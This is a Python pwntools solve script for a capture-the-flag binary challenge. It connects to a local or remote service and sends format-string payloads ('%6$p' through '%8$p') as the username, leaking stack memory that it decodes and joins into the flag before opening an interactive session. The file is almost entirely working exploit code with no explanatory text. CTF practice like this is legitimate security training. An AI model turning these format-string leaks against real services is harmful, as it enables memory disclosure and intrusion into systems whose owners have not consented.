from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./chall_patched"
exe = context.binary = ELF(_path, checksec=False)
libc = ELF("./libc.so.6", checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(_path)

def _sendline(_rgx, _data):
    chall.sendlineafter(_rgx, _data)

def check():
    chall.interactive()
    exit()

def main():
    global chall
    flag = ''
    for i in range(3):
        chall = conn()
        _sendline(b'Enter username: ', b'%' + str(i + 6).encode() + b'$p')
        _sendline(b'Enter password1: ', b'123113')
        _sendline(b'Enter password2: ', b'123113')
        chall.recvuntil(b'password for user ')
        flag = flag + bytes.fromhex(chall.recvline()[:-1][2:].decode()).decode()[::-1]
        chall.close()
    print(flag)
    check()

if __name__ == "__main__":
    main()
